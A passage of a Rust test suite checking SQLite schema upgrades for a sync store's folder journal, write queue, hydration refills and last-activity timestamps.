             INSERT INTO folder_files (path, item_id, identity, content_hash, links, edge_lines, seen_at)
               VALUES ('a.md', 'a', 'id-a', 'hash-a', '[]', '[]', '2026-01-01T00:00:00Z'),
                      ('b.bin', 'other', 'id-other', 'hash-other', '[]', '[]', '2026-01-01T00:00:00Z'),
                      ('c.md', 'c', 'id-c', 'hash-c', '[]', '[]', '2026-01-01T00:00:00Z');
             INSERT INTO folder_journal (path, item_id, missing_since, kept, reason)
               VALUES ('a.md', 'a', '2026-01-01T00:00:00Z', NULL, NULL),
                      ('b.bin', 'b', '2026-01-02T00:00:00Z', 'unsure', 'offline'),
                      ('c.md', 'c', '2026-01-03T00:00:00Z', 'carried', 'd.md');",
        )
        .unwrap();
    }
    at_version(&path, OLDEST_UPGRADED);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let journal: Vec<String> = conn
        .prepare(
            "SELECT path || ' ' || item_id || ' ' || missing_since || ' ' || ifnull(kept, '-')
                    || ' ' || ifnull(reason, '-') || ' ' || ifnull(identity, '-')
                    || ' ' || ifnull(content_hash, '-')
             FROM folder_journal ORDER BY path",
        )
        .unwrap()
        .query_map([], |row| row.get(0))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(
        journal,
        [
            "a.md a 2026-01-01T00:00:00Z - - id-a hash-a",
            // Another item's binding at the path says nothing of this one.
            "b.bin b 2026-01-02T00:00:00Z unsure offline - -",
        ]
    );
    let carried = crate::folder::state::every_carried(&conn).unwrap();
    assert_eq!(carried.len(), 1);
    assert_eq!(
        (
            carried[0].item_id(),
            carried[0].home.as_str(),
            carried[0].carrier(),
            carried[0].since.as_str()
        ),
        ("c", "c.md", "d.md", "2026-01-03T00:00:00Z")
    );
}

#[test]
fn a_hold_saved_at_schema_12_keeps_its_reason_waits_on_nothing_and_names_the_forget() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    let made = shape_of(&Connection::open(&path).unwrap());
    let remembered = "the folder /Volumes/Gone cannot be reached, and the registry no longer lists it; if its volume is not mounted, mount it";
    let listed = "the folder /Volumes/Away cannot be reached; if it is gone, `folders remove` it";
    as_schema_13(&path);
    {
        let conn = Connection::open(&path).unwrap();
        conn.execute_batch(
            "DROP TABLE folder_journal;
             CREATE TABLE folder_journal (
               path TEXT NOT NULL,
               item_id TEXT NOT NULL,
               missing_since TEXT NOT NULL,
               kept TEXT CHECK (kept IN ('arriving', 'unsure', 'carried')),
               reason TEXT,
               identity TEXT,
               content_hash TEXT,
               PRIMARY KEY (path, item_id)
             ) WITHOUT ROWID;",
        )
        .unwrap();
        for (path, reason) in [
            ("a.md", remembered),
            ("b.md", listed),
            (
                "c.md",
                "2 files in other folders carry its id, and which it became cannot be told",
            ),
        ] {
            conn.execute(
                "INSERT INTO folder_journal (path, item_id, missing_since, kept, reason)
                 VALUES (?1, ?1, '2026-01-01T00:00:00Z', 'unsure', ?2)",
                [path, reason],
            )
            .unwrap();
        }
    }
    at_version(&path, 12);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let journal: Vec<(String, Option<String>)> = conn
        .prepare("SELECT reason, waits_on FROM folder_journal ORDER BY path")
        .unwrap()
        .query_map([], |row| Ok((row.get(0)?, row.get(1)?)))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap();
    assert_eq!(
        journal,
        [
            (
                format!(
                    "{remembered}, and if it is gone, `folders forget` it and settle this file with `folders held`"
                ),
                None
            ),
            (
                format!(
                    "{listed}, then `folders forget` it and settle this file with `folders held`"
                ),
                None
            ),
            (
                "2 files in other folders carry its id, and which it became cannot be told".into(),
                None
            ),
        ]
    );
}

#[test]
fn a_queue_saved_at_schema_13_names_the_instance_each_write_was_made_for() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    let made = shape_of(&Connection::open(&path).unwrap());
    let upgraded = |instance: Option<&str>, carried_for: Option<&str>| {
        {
            let conn = Connection::open(&path).unwrap();
            conn.execute_batch(
                "DELETE FROM queue;
                 DELETE FROM meta WHERE key IN ('instance_id', 'carried_for_instance');",
            )
            .unwrap();
            for (key, value) in [
                ("instance_id", instance),
                ("carried_for_instance", carried_for),
            ] {
                if let Some(value) = value {
                    meta_set(&conn, key, value).unwrap();
                }
            }
            for (id, verdict, reason) in [
                ("waiting", None, None),
                ("dead", Some("dead"), None),
                ("moved", Some("blocked"), Some("instance_changed")),
                ("unread", Some("blocked"), Some("record_unread")),
            ] {
                conn.execute(
                    "INSERT INTO queue (id, kind, idempotency_key, payload, queued_at, verdict, reason)
                     VALUES (?1, 'create_item', ?1, '{}', '2026-01-01T00:00:00Z', ?2, ?3)",
                    rusqlite::params![id, verdict, reason],
                )
                .unwrap();
            }
        }
        as_schema_13(&path);
        let conn = open(&path).unwrap();
        assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
        assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
        assert_eq!(meta_get(&conn, "carried_for_instance").unwrap(), None);
        conn.prepare("SELECT id, made_for FROM queue ORDER BY id")
            .unwrap()
            .query_map([], |row| Ok((row.get(0)?, row.get(1)?)))
            .unwrap()
            .collect::<rusqlite::Result<Vec<(String, Option<String>)>>>()
            .unwrap()
    };
    let made_for = |pairs: [(&str, Option<&str>); 4]| {
        pairs
            .map(|(id, instance)| (id.to_string(), instance.map(str::to_string)))
            .to_vec()
    };
    assert_eq!(
        upgraded(Some("one"), Some("other")),
        made_for([
            ("dead", Some("one")),
            ("moved", Some("")),
            ("unread", Some("other")),
            ("waiting", Some("one")),
        ])
    );
    // A hold carried for no instance was laid by the instance the copy names.
    assert_eq!(
        upgraded(Some("one"), None),
        made_for([
            ("dead", Some("one")),
            ("moved", Some("")),
            ("unread", Some("one")),
            ("waiting", Some("one")),
        ])
    );
    // Made for none, a write held `record_unread` goes to the instance
    // the copy is built from, as one queued before any instance does.
    assert_eq!(
        upgraded(None, None),
        made_for([
            ("dead", None),
            ("moved", Some("")),
            ("unread", None),
            ("waiting", None),
        ])
    );
}

#[test]
fn a_queue_saved_at_schema_13_numbers_on_from_its_highest_write_and_records_no_answer_number() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    {
        let conn = Connection::open(&path).unwrap();
        for (seq, id, verdict, answered_at) in [
            (
                3,
                "answered",
                Some("accepted"),
                Some("2026-01-01T00:00:01Z"),
            ),
            (7, "waiting", None, None),
        ] {
            conn.execute(
                "INSERT INTO queue (seq, id, kind, idempotency_key, payload, queued_at, verdict, answered_at)
                 VALUES (?1, ?2, 'upload_blob', ?2, '{}', '2026-01-01T00:00:00Z', ?3, ?4)",
                rusqlite::params![seq, id, verdict, answered_at],
            )
            .unwrap();
        }
    }
    as_schema_13(&path);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(
        meta_get(&conn, META_QUEUE_SEQ).unwrap().as_deref(),
        Some("7")
    );
    let numbers: Vec<(i64, Option<i64>)> = queued_writes(&conn)
        .unwrap()
        .into_iter()
        .map(|write| (write.seq, write.answered_after_seq))
        .collect();
    assert_eq!(numbers, [(3, None), (7, None)]);
    conn.execute("DELETE FROM queue WHERE seq = 7", []).unwrap();
    let next = enqueue(
        &conn,
        &NewWrite {
            kind: crate::model::WriteKind::UploadBlob,
            item_id: None,
            to_id: None,
            edge_id: None,
            namespace: None,
            tag: None,
            blob: Some("a-blob"),
            base_version: None,
            payload: "{}",
            depends_on: &[],
        },
    )
    .unwrap();
    assert_eq!(
        next.seq, 8,
        "the write took a number the upgraded store had given"
    );
}

#[test]
fn a_write_takes_the_instance_the_copy_names_as_it_is_queued() {
    let conn = open_in_memory().unwrap();
    let made_for = |id: &str| -> Option<String> {
        conn.query_row("SELECT made_for FROM queue WHERE id = ?1", [id], |row| {
            row.get(0)
        })
        .unwrap()
    };
    let queue = || {
        enqueue(
            &conn,
            &NewWrite {
                kind: crate::model::WriteKind::CreateItem,
                item_id: None,
                to_id: None,
                edge_id: None,
                namespace: None,
                tag: None,
                blob: None,
                base_version: None,
                payload: "{}",
                depends_on: &[],
            },
        )
        .unwrap()
        .id
    };
    let before = queue();
    meta_set(&conn, META_INSTANCE_ID, "one").unwrap();
    let after = queue();
    assert_eq!(made_for(&before), None);
    assert_eq!(made_for(&after).as_deref(), Some("one"));
}

#[test]
fn a_comment_or_a_line_break_is_no_change_of_shape() {
    assert_eq!(
        statement(
            "CREATE TABLE t (\n  -- why's\n  a TEXT, /* more\n \"here\" */ b INTEGER -- end\n)"
        ),
        statement("CREATE TABLE t (a TEXT, b INTEGER)")
    );
    assert_ne!(
        statement("CREATE TABLE t (a TEXT)"),
        statement("CREATE TABLE t (a INTEGER)")
    );
}

#[test]
fn what_a_string_or_a_quoted_name_holds_is_a_change_of_shape() {
    for (one, other) in [
        ("'porter unicode61'", "'porter  unicode61'"),
        ("'a -- b'", "'a'"),
        ("'it''s here'", "'it''shere'"),
        ("\"a b\"", "\"ab\""),
        ("`a b`", "`ab`"),
        ("[a b]", "[ab]"),
    ] {
        assert_ne!(
            statement(&format!("CREATE TABLE t (a TEXT DEFAULT {one})")),
            statement(&format!("CREATE TABLE t (a TEXT DEFAULT {other})")),
            "{one}"
        );
    }
}

#[test]
fn the_file_schema_reopens() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    {
        let conn = open(&path).unwrap();
        upsert_item(
            &conn,
            &note("n1", "a", "b", "2026-01-01T00:00:00Z"),
            None,
            &Indexing::default(),
        )
        .unwrap();
    }
    let conn = open(&path).unwrap();
    assert!(item_held(&conn, "n1").unwrap());
}

#[cfg(unix)]
#[test]
fn a_persistent_store_that_cannot_keep_its_log_is_refused_not_opened_in_another_mode() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    // This file system's lock-less access has no shared memory, so SQLite
    // keeps the mode it had when asked for WAL.
    let nolock = Connection::open_with_flags_and_vfs(
        &path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_WRITE | rusqlite::OpenFlags::SQLITE_OPEN_CREATE,
        "unix-none",
    )
    .unwrap();
    let mode: String = nolock
        .query_row("PRAGMA journal_mode = WAL", [], |row| row.get(0))
        .unwrap();
    assert_eq!(mode, "delete", "the witness: WAL cannot be had here");
    let refused = super::open::prepare(&nolock, None);
    assert!(
        matches!(&refused, Err(CoreError::Store(message)) if message.contains("write-ahead")),
        "{refused:?}"
    );
    // An in-memory store is not held in WAL and is not refused.
    super::open_in_memory().unwrap();
    // The witness: the store opens where WAL can be had.
    super::open(&path).unwrap();
}

#[test]
fn a_queue_saved_at_schema_15_is_upgraded_to_hold_a_named_only_delete() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    let made = shape_of(&Connection::open(&path).unwrap());
    queue_one(&Connection::open(&path).unwrap());
    as_schema_15(&path);
    let named = "INSERT INTO queue (id, kind, idempotency_key, payload, queued_at)
                 VALUES ('q2', 'trash_named_item', 'k2', '{}', '2026-01-01T00:00:00Z')";
    // The witness: schema 15 refuses the kind.
    let older = Connection::open(&path).unwrap();
    assert!(older.execute(named, []).is_err());

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    // A connection opened before the upgrade reads the table again.
    older.execute(named, []).unwrap();
    assert_eq!(
        queued(&path),
        [("q1".into(), "k1".into()), ("q2".into(), "k2".into())]
    );
}

#[test]
fn a_queue_saved_at_schema_14_is_upgraded_with_its_writes_and_no_claim_anchor() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    let made = shape_of(&Connection::open(&path).unwrap());
    {
        let conn = Connection::open(&path).unwrap();
        conn.execute(
            "INSERT INTO queue (seq, id, kind, idempotency_key, payload, queued_at)
             VALUES (3, 'waiting', 'upload_blob', 'waiting', '{}', '2026-01-01T00:00:00Z')",
            [],
        )
        .unwrap();
    }
    as_schema_14(&path);
    assert_eq!(
        version(&Connection::open(&path).unwrap()).unwrap(),
        14,
        "the store was not given schema 14"
    );
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let writes = queued_writes(&conn).unwrap();
    assert_eq!(writes.len(), 1);
    assert_eq!(writes[0].id, "waiting");
    assert!(
        !note_in_flight(&conn, "waiting").unwrap(),
        "the upgraded write did not begin a run at its first in-flight answer"
    );
}

fn built_copy(path: &Path) {
    let conn = open(path).unwrap();
    queue_one(&conn);
    for (key, value) in [
        (META_INSTANCE_ID, "instance"),
        (META_EVENT_CURSOR, "7"),
        (crate::reach::FENCE, &"a".repeat(64)),
        (META_SLICE_TYPES, r#"["core.note"]"#),
        (META_SLICE_TIER, "feed"),
    ] {
        meta_set(&conn, key, value).unwrap();
    }
}

#[test]
fn a_complete_copy_upgraded_from_schema_17_owes_a_refill_in_place_with_its_queue_kept() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    // The witness: an open at this version owes nothing.
    let conn = open(&path).unwrap();
    assert!(hydrated(&conn).unwrap());
    assert_eq!(refill(&conn).unwrap(), None);
    crate::store::restored::set_anchor(&conn, "7", "item.created a 1 t").unwrap();
    crate::store::set_cursor(&conn, "7", Some(&"7".repeat(32))).unwrap();
    drop(conn);

    as_schema_17(&path);
    let conn = open(&path).unwrap();
    assert_eq!(
        refill(&conn).unwrap(),
        Some(Refill {
            instance: "instance".into(),
            reach: "a".repeat(64),
            cursor: "7".into(),
            fingerprint: Some("7".repeat(32)),
        })
    );
    assert_eq!(meta_get(&conn, META_EVENT_CURSOR).unwrap(), None);
    assert_eq!(crate::store::cursor_fingerprint(&conn).unwrap(), None);
    assert_eq!(
        crate::store::restored::anchor(&conn).unwrap(),
        Some((7, "item.created a 1 t".into())),
        "the refill has no last event to compare with a restored server's log"
    );
    assert_eq!(queued(&path), [("q1".into(), "k1".into())]);
}

#[test]
fn a_fill_interrupted_before_the_upgrade_from_schema_17_starts_from_its_first_page() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    let conn = open(&path).unwrap();
    meta_set(&conn, META_HYDRATE_STATE, HYDRATE_IN_PROGRESS).unwrap();
    meta_set(&conn, META_HYDRATE_RESUME, "{}").unwrap();
    drop(conn);

    // The witness: an open at this version keeps the fill resumable.
    assert_eq!(
        meta_get(&open(&path).unwrap(), META_HYDRATE_FROM_START).unwrap(),
        None
    );

    as_schema_17(&path);
    let conn = open(&path).unwrap();
    assert_eq!(
        meta_get(&conn, META_HYDRATE_RESUME).unwrap().as_deref(),
        Some("{}"),
        "the next hydration cannot read the log from the head the fill started from"
    );
    assert_eq!(
        meta_get(&conn, META_HYDRATE_FROM_START).unwrap().as_deref(),
        Some("1")
    );
    assert!(!hydration_complete(&conn).unwrap());
    assert_eq!(refill(&conn).unwrap(), None);
    assert_eq!(queued(&path), [("q1".into(), "k1".into())]);
}

#[test]
fn a_folders_complete_copy_upgraded_from_schema_17_owes_no_refill() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    meta_set(
        &open(&path).unwrap(),
        crate::folder::settings_file::META_FOLDER,
        "folder",
    )
    .unwrap();

    as_schema_17(&path);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert!(hydrated(&conn).unwrap());
    assert_eq!(refill(&conn).unwrap(), None);
}

#[test]
fn a_store_upgraded_from_schema_18_keeps_its_receipts_unproven_and_takes_the_made_shape() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    drop(open(&path).unwrap());
    let made = shape_of(&Connection::open(&path).unwrap());
    queue_one(&Connection::open(&path).unwrap());
    as_schema_18(&path);
    Connection::open(&path)
        .unwrap()
        .execute(
            "INSERT INTO answer_receipts (write_id, subject, id, version, removal, answered_at, seen)
             VALUES ('w', 'item', 'i', 2, 0, 1, 0)",
            [],
        )
        .unwrap();

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    assert_eq!(queued(&path), [("q1".into(), "k1".into())]);
    let kept: (Option<String>, Option<String>) = conn
        .query_row(
            "SELECT fingerprint, base FROM answer_receipts WHERE write_id = 'w'",
            [],
            |row| Ok((row.get(0)?, row.get(1)?)),
        )
        .unwrap();
    assert_eq!(kept, (None, None));
}

fn last_activity(conn: &Connection) -> Vec<(String, String, String)> {
    conn.prepare("SELECT id, updated_at, last_activity_at FROM items ORDER BY id")
        .unwrap()
        .query_map([], |row| Ok((row.get(0)?, row.get(1)?, row.get(2)?)))
        .unwrap()
        .collect::<rusqlite::Result<_>>()
        .unwrap()
}

#[test]
fn a_complete_copy_upgraded_from_schema_20_stands_in_with_each_items_change_and_owes_a_refill() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&dir.path().join("made.sqlite")).unwrap());
    built_copy(&path);
    {
        let conn = open(&path).unwrap();
        for (id, at) in [
            ("a", "2026-01-02T00:00:00.000Z"),
            ("b", "2026-01-01T00:00:00.000Z"),
        ] {
            let mut item = wire_item(id, "core.note", "active", at, serde_json::json!({}));
            item.last_activity_at = "2026-05-01T00:00:00.000Z".into();
            upsert_item(&conn, &item, None, &Default::default()).unwrap();
        }
        // The witness: this build holds the server's value, which the upgrade cannot know.
        assert_eq!(
            last_activity(&conn)[0].2,
            "2026-05-01T00:00:00.000Z".to_string()
        );
        assert_eq!(refill(&conn).unwrap(), None);
    }
    as_schema_20(&path);
    {
        let conn = Connection::open(&path).unwrap();
        let kept = r#"{"id":"a","type":"core.note","properties":{},"state":"active","tier":null,"version":1,"schema_version":1,"source":"test","source_id":null,"occurred_at":"2026-01-02T00:00:00.000Z","created_at":"2026-01-02T00:00:00.000Z","updated_at":"2026-01-02T00:00:00.000Z","capture_latitude":null,"capture_longitude":null,"trashed_at":null,"restored_at":null,"read_only":false,"tags":[]}"#;
        conn.execute(
            "INSERT INTO beneath (subject, id, row) VALUES ('item', 'a', ?1)",
            [kept],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO held_back (subject, id, row) VALUES ('item', 'a', ?1)",
            [kept],
        )
        .unwrap();
        conn.execute(
            "INSERT INTO recoveries (write_id, item_id, copy, copy_id, phase) VALUES ('q1', 'a', ?1, 'c', 'kept')",
            [kept],
        )
        .unwrap();
        conn.execute("UPDATE queue SET read = ?1 WHERE id = 'q1'", [kept])
            .unwrap();
    }

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    assert_eq!(
        last_activity(&conn),
        [
            (
                "a".into(),
                "2026-01-02T00:00:00.000Z".into(),
                "2026-01-02T00:00:00.000Z".into()
            ),
            (
                "b".into(),
                "2026-01-01T00:00:00.000Z".into(),
                "2026-01-01T00:00:00.000Z".into()
            ),
        ]
    );
    assert_eq!(
        refill(&conn).unwrap(),
        Some(Refill {
            instance: "instance".into(),
            reach: "a".repeat(64),
            cursor: "7".into(),
            fingerprint: None,
        })
    );
    assert_eq!(queued(&path), [("q1".into(), "k1".into())]);
    let stand_in = "2026-01-02T00:00:00.000Z".to_string();
    assert_eq!(
        beneath_item(&conn, "a").unwrap().unwrap().last_activity_at,
        stand_in
    );
    assert_eq!(
        restored::held_back(&conn).unwrap().0[0].last_activity_at,
        stand_in
    );
    assert_eq!(
        restored::recovery(&conn, "q1")
            .unwrap()
            .unwrap()
            .copy
            .unwrap()
            .last_activity_at,
        stand_in
    );
    let read: crate::wire::WireItem =
        serde_json::from_str(&read_of(&conn, "q1").unwrap().unwrap()).unwrap();
    assert_eq!(read.last_activity_at, stand_in);
    drop(conn);

    // A copy that stops before its refill sorts by the stand-in, marked stale.
    let core = crate::Core::open(&path, None).unwrap();
    for (direction, order) in [
        (crate::SortDirection::Descending, ["a", "b"]),
        (crate::SortDirection::Ascending, ["b", "a"]),
    ] {
        let listed = core
            .list_ids(
                &crate::ListFilters::default(),
                Some(crate::Sort {
                    field: crate::SortField::LastActivityAt,
                    direction,
                }),
            )
            .unwrap();
        assert_eq!(listed.completeness, crate::Completeness::Stale);
        assert_eq!(listed.rows, order);
    }
}

#[test]
fn a_copy_upgraded_from_schema_20_takes_the_servers_last_activity_at_for_an_item_read_again_at_its_version()
 {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    let active = "2026-02-01T00:00:00.000Z";
    let marked = "2026-03-01T00:00:00.000Z";
    // A mark moves the version and `updated_at` and leaves `last_activity_at`.
    let mut served = wire_item("m", "core.note", "active", active, serde_json::json!({}));
    served.version = 2;
    served.updated_at = marked.into();
    {
        let conn = open(&path).unwrap();
        upsert_served_item(&conn, &served, None, &Default::default()).unwrap();
        // The witness: this build holds the server's value.
        assert_eq!(last_activity(&conn)[0].2, active);
    }
    as_schema_20(&path);
    let conn = open(&path).unwrap();
    assert_eq!(last_activity(&conn)[0].2, marked);

    upsert_served_item(&conn, &served, None, &Default::default()).unwrap();
    assert_eq!(
        last_activity(&conn)[0].2,
        active,
        "the stand-in outlived the refill"
    );
    let mut stood_in = served.clone();
    stood_in.last_activity_at = marked.into();
    upsert_served_item(&conn, &stood_in, None, &Default::default()).unwrap();
    assert_eq!(
        last_activity(&conn)[0].2,
        active,
        "a stand-in kept beneath took the server's place"
    );
}

#[test]
fn an_empty_store_upgraded_from_schema_20_takes_the_made_shape_and_owes_nothing() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&path).unwrap());
    as_schema_20(&path);
    assert_eq!(version(&Connection::open(&path).unwrap()).unwrap(), 20);

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    assert!(last_activity(&conn).is_empty());
    assert_eq!(refill(&conn).unwrap(), None);
}

#[test]
fn a_folders_complete_copy_upgraded_from_schema_20_owes_no_refill() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    built_copy(&path);
    {
        let conn = open(&path).unwrap();
        let item = wire_item(
            "a",
            "core.note",
            "active",
            "2026-01-02T00:00:00.000Z",
            serde_json::json!({}),
        );
        upsert_item(&conn, &item, None, &Default::default()).unwrap();
        meta_set(&conn, crate::folder::settings_file::META_FOLDER, "folder").unwrap();
    }

    as_schema_20(&path);
    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert!(hydrated(&conn).unwrap());
    assert_eq!(refill(&conn).unwrap(), None);
    assert_eq!(last_activity(&conn)[0].2, "2026-01-02T00:00:00.000Z");
}

const COUNTED: [&str; 10] = [
    "create_item",
    "update_item",
    "delete_item",
    "trash_named_item",
    "restore_item",
    "transition_item",
    "replace_tags",
    "add_tag",
    "remove_tag",
    "write_rows",
];
const UNCOUNTED: [&str; 7] = [
    "create_edge",
    "update_edge",
    "delete_edge",
    "write_extension",
    "delete_extension",
    "upload_blob",
    "undo_rows",
];

#[test]
fn a_waiting_write_shows_its_time_only_for_the_kinds_and_verdicts_that_count() {
    let conn = conn();
    let held = "2026-01-01T00:00:00.000Z";
    let queued = "2026-06-01T00:00:00.000Z";
    let mut item = wire_item("a", "core.note", "active", held, serde_json::json!({}));
    item.last_activity_at = held.into();
    upsert_item(&conn, &item, None, &Default::default()).unwrap();
    let shown = |conn: &Connection| -> String {
        conn.query_row(
            "SELECT last_activity_at FROM items WHERE id = 'a'",
            [],
            |r| r.get(0),
        )
        .unwrap()
    };
    let mut at = 0;
    for kind in COUNTED.iter().chain(UNCOUNTED.iter()) {
        let counted = COUNTED.contains(kind);
        for (verdict, waits) in [
            (None, true),
            (Some("blocked"), true),
            (Some("dead"), true),
            (Some("accepted"), false),
            (Some("refused"), false),
        ] {
            at += 1;
            conn.execute(
                "INSERT INTO queue (id, kind, item_id, idempotency_key, payload, queued_at, verdict)
                 VALUES (?1, ?2, 'a', ?1, '{}', ?3, ?4)",
                rusqlite::params![format!("w{at}"), kind, queued, verdict],
            )
            .unwrap();
            let expected = if counted && waits { queued } else { held };
            assert_eq!(
                shown(&conn),
                expected,
                "{kind} with verdict {verdict:?} should show {expected}"
            );
            conn.execute("DELETE FROM queue WHERE id = ?1", [format!("w{at}")])
                .unwrap();
            assert_eq!(shown(&conn), held, "{kind} gone leaves the server's time");
        }
    }
}

#[test]
fn a_folder_store_upgraded_from_schema_21_keeps_each_bindings_tag_record_as_its_items() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    let made = shape_of(&open(&path).unwrap());
    as_schema_21(&path);
    let own = |line: i64| {
        format!(
            r#"{{"line":{line},"agreed":{{"type":"core.note","tier":null,"tags":["a"],"state":"active","occurred_at":""}},"moved":{{"tags_added":["b"],"tags_removed":[],"states":[]}}}}"#
        )
    };
    {
        let conn = Connection::open(&path).unwrap();
        assert_eq!(version(&conn).unwrap(), 21);
        let mut bind = conn
            .prepare(
                "INSERT INTO folder_files (path, item_id, content_hash, links, edge_lines, held, own, seen_at)
                 VALUES (?1, ?2, 'hash', '[]', '[]', NULL, ?3, 'then')",
            )
            .unwrap();
        for (at, item, own) in [
            ("a.md", "a", Some(own(3))),
            ("b.md", "b", None),
            ("c.md", "c", Some("unreadable".to_string())),
            ("d-high.md", "d", Some(own(5))),
            ("d-low.md", "d", Some(own(2))),
        ] {
            bind.execute(rusqlite::params![at, item, own]).unwrap();
        }
    }

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    assert_eq!(shape_of(&conn), made, "the upgrade made another shape");
    let tags = |item: &str| {
        crate::folder::shown::shown(&conn, item)
            .unwrap()
            .and_then(|shown| shown.tags)
    };
    let kept = tags("a").expect("the binding's tag record is the item's");
    assert_eq!(
        (kept.line(), kept.agreed().tags.clone()),
        (3, vec!["a".to_string()])
    );
    assert_eq!(
        kept.at(Some(3)).map(|moved| moved.added.clone()),
        Some(["b".to_string()].into()),
        "one binding proves its tag record's line"
    );
    assert_eq!(
        tags("b"),
        None,
        "a binding with no record gives its item none"
    );
    assert_eq!(tags("c"), None, "an unreadable record proves nothing");
    let joined = tags("d").expect("two bindings' records become one");
    assert_eq!(joined.line(), 5, "the highest line wins");
    assert_eq!(
        joined.at(Some(5)),
        None,
        "two bindings may show different tags, so neither proves its line"
    );
    let bindings: i64 = conn
        .query_row("SELECT COUNT(*) FROM folder_files", [], |row| row.get(0))
        .unwrap();
    assert_eq!(bindings, 5, "the upgrade lost a binding");
}

#[test]
fn a_folder_store_upgraded_from_schema_21_proves_the_line_an_items_one_binding_carried() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("core.sqlite");
    {
        let conn = open(&path).unwrap();
        crate::store::put_server_item(
            &conn,
            &crate::store::testing::note("e", "e", "e\n", "2026-01-01T00:00:00Z"),
            None,
            &marfa_rules::catalog::Catalog::empty(),
        )
        .unwrap();
        conn.execute("UPDATE items SET version = 7 WHERE id = 'e'", [])
            .unwrap();
        for (id, state) in [("g", "trashed"), ("h", "active")] {
            crate::store::put_server_item(
                &conn,
                &crate::store::testing::note(id, id, "g\n", "2026-01-01T00:00:00Z"),
                None,
                &marfa_rules::catalog::Catalog::empty(),
            )
            .unwrap();
            conn.execute(
                "UPDATE items SET version = 9, state = ?2 WHERE id = ?1",
                [id, state],
            )
            .unwrap();
        }
        conn.execute(
            "INSERT INTO tags (item_id, tag, position) VALUES ('g', 'k1', 0)",
            [],
        )
        .unwrap();
        crate::store::upsert_edge(
            &conn,
            &crate::store::testing::wire_edge("g-shelf", "g", "shelf", "about"),
        )
        .unwrap();
    }
    as_schema_21(&path);
    let own = r#"{"line":3,"agreed":{"type":"core.note","tier":null,"tags":["a"],"state":"active","occurred_at":""},"moved":{"tags_added":[],"tags_removed":[],"states":[]}}"#;
    let shelf = r#"[{"edge_type":"about","end":"from","other":"shelf"}]"#;
    {
        let conn = Connection::open(&path).unwrap();
        let mut bind = conn
            .prepare(
                "INSERT INTO folder_files (path, item_id, content_hash, links, edge_lines, edit_line, own, seen_at, bases)
                 VALUES (?1, ?2, 'hash', '[]', ?3, ?4, ?5, 'then', ?6)",
            )
            .unwrap();
        for (at, item, lines, edit_line, own, bases) in [
            ("a.md", "a", shelf, None, Some(own), None),
            ("b.md", "b", "[]", Some(4), None, None),
            ("d-high.md", "d", shelf, Some(5), None, None),
            ("d-low.md", "d", "[]", Some(2), None, None),
            ("e.md", "e", "unreadable", Some(1), None, None),
            ("f.png", "f", "[]", Some(6), None, None),
            (
                "copy.md",
                "copy",
                "[]",
                Some(1),
                None,
                Some(r#"{"seeded":true,"copy_of":"a"}"#),
            ),
        ] {
            bind.execute(rusqlite::params![at, item, lines, edit_line, own, bases])
                .unwrap();
        }
    }

    let conn = open(&path).unwrap();
    assert_eq!(version(&conn).unwrap(), SCHEMA_VERSION);
    let edges = |item: &str| {
        crate::folder::shown::shown(&conn, item)
            .unwrap()
            .and_then(|shown| shown.edges)
    };
    let proven = |item: &str| {
